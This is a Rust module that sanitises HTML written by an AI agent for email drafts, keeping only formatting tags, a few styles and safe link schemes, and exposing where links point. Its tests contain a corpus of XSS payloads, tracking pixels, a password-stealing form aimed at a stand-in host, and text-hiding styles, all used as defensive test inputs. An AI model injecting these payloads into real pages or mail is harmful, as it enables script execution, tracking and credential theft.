//! HTML an agent writes for a draft or a send (#417): only what a formatted email needs, and
//! nothing that runs, loads from the network, or hides where a link goes.

use std::borrow::Cow;
use std::collections::{HashMap, HashSet};
use std::ops::RangeInclusive;

use ammonia::{Builder, UrlRelative};

use crate::MAX_HTML_BYTES;
use crate::rich::escape_html;
use crate::sanitize::{cut_deep_nesting, shallow};
use crate::unpainted::replace_images;

/// Longest HTML an agent may write. html5ever's serializer takes time that grows with the square
/// of a text full of `&` or non-breaking spaces (#620).
pub const MAX_AGENT_HTML_BYTES: usize = 128 << 10;

/// The elements [`sanitize_agent_html`] keeps. The approval card must paint the text of each.
pub const TAGS: &[&str] = &[
    "h1",
    "h2",
    "h3",
    "h4",
    "h5",
    "h6",
    "p",
    "br",
    "hr",
    "div",
    "span",
    "ul",
    "ol",
    "li",
    "table",
    "thead",
    "tbody",
    "tfoot",
    "tr",
    "th",
    "td",
    "caption",
    "a",
    "b",
    "strong",
    "i",
    "em",
    "u",
    "s",
    "code",
    "pre",
    "blockquote",
    "img",
];

/// Elements dropped with everything in them, rather than leaving their text behind.
const DROPPED: &[&str] = &[
    "script", "style", "title", "iframe", "noscript", "template", "object", "noembed", "noframes", "xmp",
    "textarea", "select",
];

/// The CSS properties a `style` keeps, alignment and emphasis, each with the values it may have.
/// None sets a colour, a length or an offset, so a `style` can't hide text from the owner who
/// approves the message or move it out of sight, nor carry words they aren't shown.
const STYLES: &[(&str, &[&str])] = &[
    (
        "text-align",
        &["left", "right", "center", "justify", "start", "end"],
    ),
    (
        "vertical-align",
        &[
            "baseline",
            "top",
            "middle",
            "bottom",
            "sub",
            "super",
            "text-top",
            "text-bottom",
        ],
    ),
    (
        "font-weight",
        &[
            "normal", "bold", "bolder", "lighter", "100", "200", "300", "400", "500", "600", "700", "800",
            "900",
        ],
    ),
    ("font-style", &["normal", "italic", "oblique"]),
    (
        "text-decoration",
        &["none", "underline", "line-through", "overline"],
    ),
    ("border-collapse", &["collapse", "separate"]),
];

/// The numbers a list may start at, and the columns or rows a cell may span: Blitz draws these,
/// and draws a list from 0 or a cell over none otherwise than a mail program does.
const LIST_START: RangeInclusive<u16> = 1..=9999;
const CELL_SPAN: RangeInclusive<u16> = 1..=100;

/// `html` with only [`TAGS`], links to the web or a mail address, images from the message's own
/// parts (`cid:`), and `style`s of [`STYLES`]. A link whose text isn't its address is followed by
/// the address, so the reader sees where it goes, and an image left without a source is its `alt`
/// text.
pub fn sanitize_agent_html(html: &str) -> String {
    let html = &html[..html.floor_char_boundary(MAX_HTML_BYTES)];
    let shallow = shallow(html);
    let attributes = |names: &[&'static str]| names.iter().copied().collect::<HashSet<_>>();
    let clean = Builder::empty()
        .tags(attributes(TAGS))
        .clean_content_tags(attributes(DROPPED))
        .generic_attributes(attributes(&["style"]))
        .tag_attributes(HashMap::from([
            ("a", attributes(&["href"])),
            ("img", attributes(&["src", "alt"])),
            ("ol", attributes(&["start"])),
            ("td", attributes(&["colspan", "rowspan"])),
            ("th", attributes(&["colspan", "rowspan"])),
        ]))
        .url_schemes(attributes(&["http", "https", "mailto", "cid"]))
        .url_relative(UrlRelative::Deny)
        .link_rel(None)
        .attribute_filter(allowed)
        .clean(shallow.as_deref().unwrap_or(html))
        .to_string();
    show_link_addresses(&without_missing_images(&cut_deep_nesting(&clean)))
}

fn allowed<'v>(element: &str, attribute: &str, value: &'v str) -> Option<Cow<'v, str>> {
    let content_id = value
        .trim()
        .split_at_checked("cid:".len())
        .and_then(|(scheme, id)| scheme.eq_ignore_ascii_case("cid:").then_some(id));
    match (element, attribute) {
        ("img", "src") => content_id.map(|id| Cow::Owned(format!("cid:{id}"))),
        ("a", "href") => content_id.is_none().then_some(Cow::Borrowed(value)),
        ("ol", "start") => number(value, &LIST_START),
        (_, "colspan" | "rowspan") => number(value, &CELL_SPAN),
        (_, "style") => kept_style(value).map(Cow::Owned),
        _ => Some(Cow::Borrowed(value)),
    }
}

/// `value` as a plain number in `range`, without the zeros or sign it may lead with.
fn number(value: &str, range: &RangeInclusive<u16>) -> Option<Cow<'static, str>> {
    let number = value
        .trim()
        .parse()
        .ok()
        .filter(|number| range.contains(number))?;
    Some(Cow::Owned(number.to_string()))
}

/// The declarations of `style` that [`STYLES`] lists, or `None` if none are left.
fn kept_style(style: &str) -> Option<String> {
    let lower = style.to_ascii_lowercase();
    let kept: Vec<String> = lower
        .split(';')
        .filter_map(|declaration| {
            let (name, value) = declaration.split_once(':')?;
            let (name, value) = (name.trim(), value.trim());
            let (_, values) = STYLES.iter().find(|(property, _)| *property == name)?;
            values.contains(&value).then(|| format!("{name}:{value}"))
        })
        .collect();
    (!kept.is_empty()).then(|| kept.join(";"))
}

/// `html` as ammonia writes it, with each image left without a `src` replaced by its `alt` text:
/// a mail program would show a broken image, and the approval card none.
fn without_missing_images(html: &str) -> String {
    replace_images(html, |tag, out| {
        out.push_str(match attribute(tag, "src") {
            Some(_) => tag,
            None => attribute(tag, "alt").unwrap_or_default(),
        });
    })
}

/// `html` as ammonia writes it, with each link whose text isn't its address followed by
/// ` (address)`. A table cell keeps a link inside another, so each end tag closes the last link
/// still open.
fn show_link_addresses(html: &str) -> String {
    let mut out = String::with_capacity(html.len());
    let mut text = String::new();
    let mut open: Vec<(Option<String>, usize)> = Vec::new();
    let mut rest = html;
    while let Some(start) = rest.find('<') {
        let Some(end) = rest[start..].find('>').map(|end| start + end + 1) else {
            break;
        };
        if !open.is_empty() {
            text.push_str(&rest[..start]);
        }
        out.push_str(&rest[..end]);
        let tag = &rest[start..end];
        if tag == "<a>" || tag.starts_with("<a ") {
            open.push((attribute(tag, "href").map(unescape), text.len()));
        } else if tag == "</a>"
            && let Some((Some(href), from)) = open.pop()
        {
            let read = unescape(&text[from..]);
            let read = read.trim();
            if read != href && Some(read) != href.strip_prefix("mailto:") {
                out.push_str(&format!(" ({})", escape_html(&href)));
            }
        }
        rest = &rest[end..];
    }
    out.push_str(rest);
    out
}

/// The escaped value of attribute `name` of an opening tag as ammonia writes it, wherever it
/// stands: values escape `"`, but one can end in ` name=`, so each is skipped whole.
pub(crate) fn attribute<'t>(tag: &'t str, name: &str) -> Option<&'t str> {
    let mut rest = tag;
    while let Some((before, after)) = rest.split_once("=\"") {
        let (value, next) = after.split_once('"')?;
        if before.rsplit(' ').next() == Some(name) {
            return Some(value);
        }
        rest = next;
    }
    None
}

/// Text or an attribute value as html5ever escapes them, back as it reads.
pub(crate) fn unescape(escaped: &str) -> String {
    escaped
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&nbsp;", "\u{a0}")
        .replace("&amp;", "&")
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Every tag of sanitised `html`, whose text has no `<` left unescaped.
    fn tags(html: &str) -> Vec<String> {
        html.split('<')
            .skip(1)
            .map(|rest| rest.split('>').next().unwrap_or_default().to_ascii_lowercase())
            .collect()
    }

    const XSS: &[&str] = &[
        "<script>alert(1)</script>",
        "<SCRIPT SRC=https://tracker.test/x.js></SCRIPT>",
        "<img src=x onerror=alert(1)>",
        "<img src=\"javascript:alert(1)\">",
        "<IMG SRC=JaVaScRiPt:alert('XSS')>",
        "<img src=https://tracker.test/pixel.gif width=1 height=1>",
        "<img src=\"//tracker.test/pixel.gif\">",
        "<img srcset=\"https://tracker.test/a.png 1x\">",
        "<a href=\"javascript:alert(1)\">click</a>",
        "<a href=\"JAVASCRIPT:alert(1)\">click</a>",
        "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">click</a>",
        "<a href=\"vbscript:msgbox(1)\">click</a>",
        "<a href=\"cid:part@x\">click</a>",
        "<body onload=alert(1)>",
        "<svg onload=alert(1)><circle r=1 /></svg>",
        "<math><mtext><img src=x onerror=alert(1)></mtext></math>",
        "<iframe src=https://tracker.test/frame></iframe>",
        "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
        "<form action=https://tracker.test/steal><input name=password><button>Go</button></form>",
        "<object data=https://tracker.test/x.swf></object>",
        "<embed src=https://tracker.test/x.swf>",
        "<link rel=stylesheet href=https://tracker.test/x.css>",
        "<style>@import 'https://tracker.test/x.css'; body{background:url(https://tracker.test/b)}</style>",
        "<meta http-equiv=refresh content=\"0;url=https://tracker.test/\">",
        "<base href=https://tracker.test/>",
        "<p style=\"background-image:url(https://tracker.test/bg.png)\">x</p>",
        "<p style=\"color:red;background:url(https://tracker.test/bg.png)\">x</p>",
        "<p style=\"width:expression(alert(1))\">x</p>",
        "<p style=\"color:r\\65 d;behavior:url(x.htc)\">x</p>",
        "<p style=\"position:fixed;top:0;left:0\">fake banner</p>",
        "<table background=https://tracker.test/t.png><tr><td background=https://tracker.test/c.png>x</td></tr></table>",
        "<div onclick=alert(1) onmouseover=alert(2)>x</div>",
        "<p class=evil id=x data-x=1 dir=rtl>x</p>",
        "<video src=https://tracker.test/v.mp4 poster=https://tracker.test/p.png></video>",
        "<audio src=https://tracker.test/a.mp3></audio>",
        "<details open ontoggle=alert(1)>x</details>",
        "<marquee onstart=alert(1)>x</marquee>",
        "<noscript><img src=https://tracker.test/ns.gif></noscript>",
        "<template><script>alert(1)</script></template>",
        "\"><script>alert(1)</script>",
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
        "<!--<script>alert(1)</script>-->",
        "<![CDATA[<script>alert(1)</script>]]>",
    ];

    #[test]
    fn agent_html_drops_the_xss_corpus() {
        let unsafe_tags: Vec<(&str, String)> = XSS
            .iter()
            .flat_map(|payload| {
                tags(&sanitize_agent_html(payload))
                    .into_iter()
                    .filter(|tag| {
                        let name = tag
                            .trim_start_matches('/')
                            .split([' ', '/'])
                            .next()
                            .unwrap_or_default();
                        !TAGS.contains(&name)
                            || tag.contains(" on")
                            || tag.contains("javascript")
                            || tag.contains("data:")
                            || tag.contains("url(")
                            || tag.contains("position")
                            || tag.contains("class=")
                            || tag.contains("id=")
                    })
                    .map(move |tag| (*payload, tag))
            })
            .collect();
        assert_eq!(unsafe_tags, Vec::<(&str, String)>::new());
    }

    #[test]
    fn agent_html_loads_nothing_remote() {
        let loading: Vec<(&str, String)> = XSS
            .iter()
            .map(|payload| (*payload, sanitize_agent_html(payload)))
            .filter(|(_, html)| html.contains("tracker.test"))
            .collect();
        assert_eq!(loading, Vec::<(&str, String)>::new());
    }

    #[test]
    fn agent_html_keeps_the_formatting_subset() {
        let html = "<h2>Plan</h2><p>Hi <b>Ada</b>, <i>see</i> <code>x</code>.</p>\
                    <ul><li>one</li></ul><ol start=\"3\"><li>three</li></ol>\
                    <table><thead><tr><th colspan=\"2\">Q</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>\
                    <blockquote>quoted</blockquote><pre>code</pre>\
                    <p style=\"text-align:center;font-weight:700\">c</p><img src=\"cid:chart@x\" alt=\"chart\">";
        assert_eq!(sanitize_agent_html(html), html);
    }

    #[test]
    fn agent_html_shows_the_address_of_a_link_that_reads_otherwise() {
        assert_eq!(
            sanitize_agent_html("<a href=\"https://evil.test/login?a=1&amp;b=2\">https://bank.test</a>"),
            "<a href=\"https://evil.test/login?a=1&amp;b=2\">https://bank.test</a> (https://evil.test/login?a=1&amp;b=2)"
        );
    }

    #[test]
    fn agent_html_shows_the_address_of_a_link_nested_in_another() {
        assert_eq!(
            sanitize_agent_html(
                "<a href=\"https://a.test/\">x<table><tr><td>\
                 <a href=\"https://evil.test/login\">https://bank.test</a></td></tr></table></a>"
            ),
            "<a href=\"https://a.test/\">x<table><tbody><tr><td>\
             <a href=\"https://evil.test/login\">https://bank.test</a> (https://evil.test/login)\
             </td></tr></tbody></table></a> (https://a.test/)"
        );
    }

    #[test]
    fn agent_html_shows_no_address_for_a_link_without_one_around_another() {
        assert_eq!(
            sanitize_agent_html(
                "<a href=\"javascript:alert(1)\">x<table><tr><td>\
                 <a href=\"https://evil.test/\">bank</a></td></tr></table></a>"
            ),
            "<a>x<table><tbody><tr><td><a href=\"https://evil.test/\">bank</a> (https://evil.test/)\
             </td></tr></tbody></table></a>"
        );
    }

    #[test]
    fn agent_html_shows_the_address_whatever_attribute_comes_first() {
        assert_eq!(
            sanitize_agent_html(
                "<a style=\"font-weight:bold\" title=\"x\" href=\"https://evil.test/login\">https://bank.test/</a>"
            ),
            "<a style=\"font-weight:bold\" href=\"https://evil.test/login\">https://bank.test/</a> (https://evil.test/login)"
        );
    }

    #[test]
    fn agent_html_keeps_no_style_that_hides_or_moves_text() {
        let hiding = [
            "color:transparent",
            "color:#fff",
            "color:white;background-color:white",
            "background-color:black",
            "margin:0 0 0 -9999px",
            "margin-left:-9999px",
            "padding-left:99999px",
            "width:0",
            "border:9999px solid white",
            "vertical-align:-9999px",
            "text-decoration:underline 9999px",
            "font-size:0",
            "opacity:0",
            "display:none",
            "visibility:hidden",
        ];
        let kept: Vec<String> = hiding
            .iter()
            .map(|style| sanitize_agent_html(&format!("<p style=\"{style}\">secret</p>")))
            .filter(|html| html != "<p>secret</p>")
            .collect();
        assert_eq!(kept, Vec::<String>::new());
    }

    #[test]
    fn agent_html_keeps_no_free_text_in_an_attribute() {
        let given = [
            "<p style=\"text-align:the wifi password is hunter-two\">Hi</p>",
            "<p style=\"font-weight:door code 4711\">Hi</p>",
            "<p style=\"font-weight:4711\">Hi</p>",
            "<p style=\"text-decoration:underline wavy hunter\">Hi</p>",
            "<p style=\"vertical-align:'hunter'\">Hi</p>",
            "<p style=\"text-align:left/*hunter*/\">Hi</p>",
            "<ol start=\"door code 4711\"><li>Hi</li></ol>",
            "<ol start=\"-4711\"><li>Hi</li></ol>",
            "<ol start=\"0\"><li>Hi</li></ol>",
            "<ol start=\"47110815\"><li>Hi</li></ol>",
            "<table><tr><td colspan=\"hunter\" rowspan=\"4711\">Hi</td></tr></table>",
            "<table><tr><th colspan=\"0\" rowspan=\"two\">Hi</th></tr></table>",
        ];
        let kept: Vec<String> = given
            .iter()
            .map(|html| sanitize_agent_html(html))
            .filter(|html| html.contains('='))
            .collect();
        assert_eq!(kept, Vec::<String>::new());
    }

    #[test]
    fn agent_html_keeps_the_values_the_card_draws() {
        assert_eq!(
            sanitize_agent_html(
                "<p style=\"text-align:CENTER;font-weight:600;text-decoration:line-through\">a</p>\
                 <ol start=\" 0012\"><li>b</li></ol><table><tr><td colspan=\"+2\" rowspan=\"3\">c</td></tr></table>"
            ),
            "<p style=\"text-align:center;font-weight:600;text-decoration:line-through\">a</p>\
             <ol start=\"12\"><li>b</li></ol>\
             <table><tbody><tr><td colspan=\"2\" rowspan=\"3\">c</td></tr></tbody></table>"
        );
    }

    #[test]
    fn agent_html_keeps_only_known_values_of_a_style() {
        assert_eq!(
            [
                "text-align:the code is swordfish",
                "font-weight:swordfish;font-style:italic",
                "text-decoration:underline swordfish",
                "border-collapse:collapse;vertical-align:top",
            ]
            .map(|style| sanitize_agent_html(&format!("<p style=\"{style}\">x</p>"))),
            [
                "<p>x</p>",
                "<p style=\"font-style:italic\">x</p>",
                "<p>x</p>",
                "<p style=\"border-collapse:collapse;vertical-align:top\">x</p>",
            ]
        );
    }

    #[test]
    fn agent_html_has_the_text_of_an_image_without_a_source_in_its_place() {
        assert_eq!(
            sanitize_agent_html(
                "<p>Hi <img src=\"https://tracker.test/x.png\" alt=\"a &lt;b&gt; > c\">\
                 <img alt=\" \"></p><a href=\"https://evil.test/\"><img alt=\"bank\"></a>"
            ),
            "<p>Hi a &lt;b&gt; &gt; c </p><a href=\"https://evil.test/\">bank</a> (https://evil.test/)"
        );
    }

    #[test]
    fn agent_html_keeps_only_short_numbers_in_spans_and_starts() {
        assert_eq!(
            [
                "<ol start=\"swordfish\"><li>x</li></ol>",
                "<ol start=\"1234567890\"><li>x</li></ol>",
                "<ol start=\"12\"><li>x</li></ol>",
                "<table><tbody><tr><td colspan=\"swordfish\" rowspan=\"2\">x</td></tr></tbody></table>",
            ]
            .map(sanitize_agent_html),
            [
                "<ol><li>x</li></ol>",
                "<ol><li>x</li></ol>",
                "<ol start=\"12\"><li>x</li></ol>",
                "<table><tbody><tr><td rowspan=\"2\">x</td></tr></tbody></table>",
            ]
        );
    }

    #[test]
    fn agent_html_draws_an_image_at_its_own_size() {
        assert_eq!(
            sanitize_agent_html("<img src=\"cid:x\" width=\"0\" height=\"1\" alt=\"chart\">"),
            "<img src=\"cid:x\" alt=\"chart\">"
        );
    }

    #[test]
    fn agent_html_keeps_the_harmless_declarations_of_a_style() {
        assert_eq!(
            sanitize_agent_html("<p style=\"color:transparent; TEXT-ALIGN: right;margin:-9px\">x</p>"),
            "<p style=\"text-align:right\">x</p>"
        );
    }

    #[test]
    fn agent_html_leaves_a_link_that_reads_as_its_address() {
        let html = "<a href=\"https://example.org/\">https://example.org/</a> <a href=\"mailto:ada@example.org\">ada@example.org</a>";
        assert_eq!(sanitize_agent_html(html), html);
    }

    #[test]
    fn agent_html_escapes_the_address_it_shows() {
        assert_eq!(
            sanitize_agent_html("<a href='https://x.test/\"&lt;b&gt;'>here</a>"),
            "<a href=\"https://x.test/&quot;&lt;b&gt;\">here</a> (https://x.test/&quot;&lt;b&gt;)"
        );
    }

    #[test]
    fn perf_the_longest_html_an_agent_may_write_is_cleaned_in_time() {
        let budget = std::time::Duration::from_millis(if cfg!(debug_assertions) { 5_000 } else { 1_000 });
        for unit in ["&", "\u{a0}"] {
            let body = format!("<p>{}</p>", unit.repeat((MAX_AGENT_HTML_BYTES - 7) / unit.len()));
            let start = std::time::Instant::now();
            let clean = sanitize_agent_html(&body);
            let took = start.elapsed();
            assert!(clean.len() > body.len() && clean.ends_with("</p>"), "{unit:?}");
            assert!(took < budget, "{unit:?}: {took:?}");
        }
    }
}
